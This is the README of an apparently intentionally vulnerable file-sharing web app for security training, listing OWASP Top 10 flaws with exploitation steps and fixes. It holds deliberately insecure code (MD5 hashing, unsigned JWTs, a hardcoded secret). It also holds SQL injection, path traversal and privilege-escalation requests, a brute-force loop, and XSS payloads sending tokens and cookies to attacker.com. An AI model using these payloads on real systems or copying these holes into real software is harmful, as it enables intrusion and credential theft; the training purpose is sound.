# 🐛 Vulnerable File Sharing Platform

**⚠️ WARNING: This application is INTENTIONALLY VULNERABLE and should NEVER be deployed in production!**

A full-stack web application designed for penetration testing practice and cybersecurity education. This platform contains multiple OWASP Top 10 vulnerabilities that students can exploit and later patch.

## 🎯 Purpose

This project serves as a hands-on learning environment for:
- Web application penetration testing
- Understanding common security vulnerabilities
- Learning secure coding practices by fixing vulnerabilities
- OWASP Top 10 vulnerability exploitation

## 🏗️ Architecture

### Technology Stack
- **Backend**: Python + FastAPI
- **Database**: PostgreSQL
- **Frontend**: HTML/Jinja2 templates + Bootstrap 5
- **Authentication**: JWT (intentionally weak implementation)

### Directory Structure
```
.
├── backend/
│   ├── api/
│   │   ├── auth.py          # Authentication endpoints
│   │   ├── files.py         # File upload/download
│   │   ├── comments.py      # Comment system
│   │   ├── admin.py         # Admin panel
│   │   └── search.py        # Search functionality
│   ├── database/
│   │   └── config.py        # Database configuration
│   └── models/
│       └── models.py        # SQLAlchemy models
├── templates/
│   ├── components/          # Header and footer
│   └── pages/               # HTML pages
├── static/
│   ├── css/                 # Stylesheets
│   └── js/                  # JavaScript files
├── uploads/                 # File upload directory
├── main.py                  # FastAPI application entry point
└── seed_data.py            # Database seeding script
```

## 🚀 Getting Started

### Prerequisites
- Python 3.11+
- PostgreSQL database
- Modern web browser

### Installation & Setup

1. **Install dependencies** (already configured in Replit):
```bash
uv add fastapi uvicorn pyjwt sqlalchemy passlib python-multipart jinja2 psycopg2-binary python-dotenv
```

2. **Initialize the database**:
```bash
python seed_data.py
```

3. **Run the application**:
```bash
uvicorn main:app --host 0.0.0.0 --port 5000 --reload
```

4. **Access the application**:
- Open your browser and navigate to the application URL
- Default admin credentials: `admin` / `admin123`
- Test user credentials: `testuser` / `password`

## 🔓 Intentional Vulnerabilities

### 1. **Broken Authentication** (OWASP A07:2021)

#### Weak Password Hashing
- **Location**: `backend/api/auth.py`
- **Vulnerability**: Passwords are hashed using MD5, which is cryptographically broken
- **Exploitation**: Use rainbow tables or hash crackers to reverse MD5 hashes
- **Code**:
```python
def hash_password(password: str) -> str:
    return hashlib.md5(password.encode()).hexdigest()
```

#### JWT None Algorithm Vulnerability
- **Location**: `backend/api/auth.py`
- **Vulnerability**: JWT accepts "none" algorithm, allowing unsigned tokens
- **Exploitation**: Create a JWT with `"alg": "none"` and no signature
- **Code**:
```python
payload = jwt.decode(token, SECRET_KEY, algorithms=["HS256", "none"], 
                     options={"verify_signature": False})
```

#### Hardcoded JWT Secret
- **Location**: `backend/api/auth.py`, `static/js/app.js`
- **Vulnerability**: Secret key is hardcoded and exposed in client-side JavaScript
- **Secret**: `super_secret_key_12345`
- **Exploitation**: Use the exposed secret to forge valid JWTs

#### No Token Expiration
- **Vulnerability**: JWT tokens never expire
- **Exploitation**: Stolen tokens remain valid indefinitely

### 2. **SQL Injection** (OWASP A03:2021)

#### Raw SQL in Search Function
- **Location**: `backend/api/search.py`
- **Vulnerability**: User input is directly concatenated into SQL query
- **Exploitation**:
```bash
# Extract all data
GET /api/search/?query=' OR '1'='1

# Extract admin password hash
GET /api/search/?query=' UNION SELECT id, username, password, email FROM users--

# Database enumeration
GET /api/search/?query=' UNION SELECT table_name, null, null, null FROM information_schema.tables--
```
- **Code**:
```python
sql = f"SELECT id, filename, description, owner_id FROM files WHERE filename LIKE '%{query}%'"
```

### 3. **Broken Access Control** (OWASP A01:2021)

#### Insecure Direct Object References (IDOR)
- **Location**: `backend/api/files.py`
- **Vulnerability**: No ownership validation on file access
- **Exploitation**:
```bash
# Access any file by ID, even private ones
GET /api/files/1
GET /api/files/2
GET /api/files/3

# Delete any user's file
DELETE /api/files/1
```

#### Missing Authorization on Admin Endpoints
- **Location**: `backend/api/admin.py`
- **Vulnerability**: Admin endpoints don't verify admin privileges
- **Exploitation**:
```bash
# Any authenticated user can access admin panel
GET /api/admin/users
Authorization: Bearer <any_valid_token>

# Any user can elevate themselves to admin
POST /api/admin/elevate/2
Authorization: Bearer <your_token>
```

#### Client-Side Access Control
- **Location**: Frontend JavaScript
- **Vulnerability**: Admin checks only in UI, not enforced server-side
- **Exploitation**: Bypass UI restrictions using API directly

### 4. **Unrestricted File Upload** (OWASP A04:2021)

#### No File Type Validation
- **Location**: `backend/api/files.py`
- **Vulnerability**: Accepts any file type, no extension whitelist
- **Exploitation**:
```bash
# Upload executable files
POST /api/files/upload
- shell.php
- reverse_shell.py
- malware.exe
```

#### Path Traversal
- **Location**: `backend/api/files.py`
- **Vulnerability**: Direct file download by path with no validation
- **Exploitation**:
```bash
# Read arbitrary system files
GET /api/files/download/path?path=/etc/passwd
GET /api/files/download/path?path=../../backend/api/auth.py
GET /api/files/download/path?path=seed_data.py
```

#### No File Size Limits
- **Vulnerability**: No upload size restrictions
- **Exploitation**: Denial of Service via large file uploads

### 5. **Cross-Site Scripting (XSS)** (OWASP A03:2021)

#### Stored XSS in Comments
- **Location**: `templates/pages/file_detail.html`
- **Vulnerability**: User comments rendered without sanitization
- **Exploitation**:
```javascript
// Post a comment with malicious script
POST /api/comments/1
{
  "content": "<script>alert('XSS')</script>"
}

// Steal tokens
{
  "content": "<script>fetch('http://attacker.com?token='+localStorage.getItem('token'))</script>"
}

// Session hijacking
{
  "content": "<img src=x onerror='new Image().src=\"http://attacker.com/steal?cookie=\"+document.cookie'>"
}
```

#### Reflected XSS in File Descriptions
- **Vulnerability**: File descriptions displayed without escaping
- **Exploitation**: Inject scripts via file upload description field

### 6. **Missing CSRF Protection** (OWASP A01:2021)

- **Location**: All API endpoints
- **Vulnerability**: No CSRF tokens required for state-changing operations
- **Exploitation**:
```html
<!-- Attacker's malicious page -->
<form action="https://vulnapp.com/api/files/upload" method="POST">
  <input type="hidden" name="file" value="malicious.php">
</form>
<script>document.forms[0].submit()</script>
```

### 7. **Sensitive Data Exposure** (OWASP A02:2021)

#### Hardcoded Credentials in Frontend
- **Location**: `static/js/app.js`
- **Vulnerability**: API keys and secrets exposed in client-side code
- **Exposed Secrets**:
```javascript
const API_KEY = "hardcoded_api_key_abc123";
const API_SECRET = "super_secret_key_12345";
```

#### Information Disclosure
- **Vulnerability**: Detailed error messages reveal system information
- **Exploitation**: Trigger errors to learn about system internals

#### Password Hash Exposure
- **Vulnerability**: SQL injection can extract password hashes
- **Exploitation**: Crack weak MD5 hashes offline

### 8. **Missing Rate Limiting** (OWASP A04:2021)

- **Location**: All endpoints
- **Vulnerability**: No rate limiting on any endpoint
- **Exploitation**:
```bash
# Brute force login
for i in {1..10000}; do
  curl -X POST /api/auth/login -d '{"username":"admin","password":"pass'$i'"}'
done

# API abuse
while true; do curl /api/admin/users; done
```

### 9. **Mass Assignment** (OWASP A04:2021)

#### Privilege Escalation via Registration
- **Location**: `backend/api/auth.py`
- **Vulnerability**: User can set `is_admin` during registration by manipulating request
- **Exploitation**:
```bash
POST /api/auth/register
{
  "username": "hacker",
  "password": "password",
  "email": "hacker@evil.com",
  "is_admin": true
}
```

### 10. **Insecure Configuration** (OWASP A05:2021)

- **Debug mode enabled**: Detailed error tracebacks exposed
- **CORS misconfiguration**: Allows requests from any origin
- **Default credentials**: Admin account with predictable password
- **Directory listing**: Upload directory may be browsable

## 🧪 Testing Guide

### Recommended Testing Tools

1. **Burp Suite** or **OWASP ZAP** - Intercepting proxy
2. **SQLMap** - Automated SQL injection
3. **JWT.io** - JWT token manipulation
4. **Postman** - API testing
5. **Browser DevTools** - Client-side analysis

### Testing Workflow

#### Phase 1: Reconnaissance
1. Browse the application as a normal user
2. View page source and JavaScript files
3. Check for exposed credentials and API keys
4. Map all API endpoints using `/docs` (FastAPI auto-generated documentation)

#### Phase 2: Authentication Bypass
1. Attempt to crack admin password using MD5 rainbow tables
2. Create a JWT with "none" algorithm
3. Forge a JWT using the exposed secret key
4. Elevate your privileges via mass assignment

#### Phase 3: Access Control Testing
1. Test IDOR on file access endpoints
2. Access admin panel without admin privileges
3. Delete other users' files
4. Elevate regular user to admin

#### Phase 4: Injection Attacks
1. Test SQL injection in search function
2. Extract user credentials from database
3. Upload files with malicious content
4. Inject XSS payloads in comments

#### Phase 5: Data Exfiltration
1. Use path traversal to read source code
2. Download sensitive files
3. Extract database schema via SQL injection

### Example Exploits

#### 1. SQL Injection - Extract All Users
```bash
curl "http://localhost:5000/api/search/?query=' UNION SELECT id, username, password, email FROM users--"
```

#### 2. JWT Forgery
```python
import jwt

payload = {
    "user_id": 1,
    "username": "admin",
    "is_admin": True
}

# Using exposed secret
token = jwt.encode(payload, "super_secret_key_12345", algorithm="HS256")
print(token)
```

#### 3. Path Traversal - Read Source Code
```bash
curl "http://localhost:5000/api/files/download/path?path=backend/api/auth.py"
```

#### 4. Privilege Escalation - Make Yourself Admin
```bash
# Get your user ID from login response
curl -X POST http://localhost:5000/api/admin/elevate/YOUR_USER_ID \
  -H "Authorization: Bearer YOUR_TOKEN"
```

## 🔧 Remediation Guide

For each vulnerability, students should:

1. **Identify** the vulnerable code
2. **Understand** why it's exploitable
3. **Implement** a secure fix
4. **Test** that the vulnerability is patched

### Recommended Fixes:

1. **Authentication**:
   - Use bcrypt or Argon2 for password hashing
   - Remove "none" algorithm support
   - Use environment variables for secrets
   - Implement token expiration

2. **SQL Injection**:
   - Use parameterized queries or ORM methods
   - Never concatenate user input into SQL

3. **Access Control**:
   - Implement proper authorization checks
   - Verify user ownership before operations
   - Use role-based access control (RBAC)

4. **File Upload**:
   - Whitelist allowed file extensions
   - Validate file content, not just extension
   - Store uploads outside web root
   - Implement file size limits

5. **XSS**:
   - Sanitize user input
   - Escape output in templates
   - Use Content Security Policy headers

6. **CSRF**:
   - Implement CSRF tokens
   - Use SameSite cookie attribute
   - Verify origin headers

7. **Secrets Management**:
   - Never hardcode credentials
   - Use environment variables
   - Implement proper secrets management

8. **Rate Limiting**:
   - Add rate limiting middleware
   - Implement account lockout after failed attempts

## 📚 Learning Resources

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [HackTheBox](https://www.hackthebox.com/)
- [OWASP Juice Shop](https://owasp.org/www-project-juice-shop/)

## ⚖️ Legal Disclaimer

This application is for **educational purposes only**. 

- Only test this application in isolated, controlled environments
- Never deploy this application to the internet
- Do not use these techniques against systems you don't own or have explicit permission to test
- Unauthorized access to computer systems is illegal

## 🤝 Contributing

Students are encouraged to:
- Add more vulnerability types
- Create challenge scenarios
- Develop automated exploit scripts
- Write detailed remediation guides

## 📝 License

This project is for educational use only. Use responsibly.

---

**Remember**: The best defense is understanding the offense. Happy (ethical) hacking! 🎓🔒
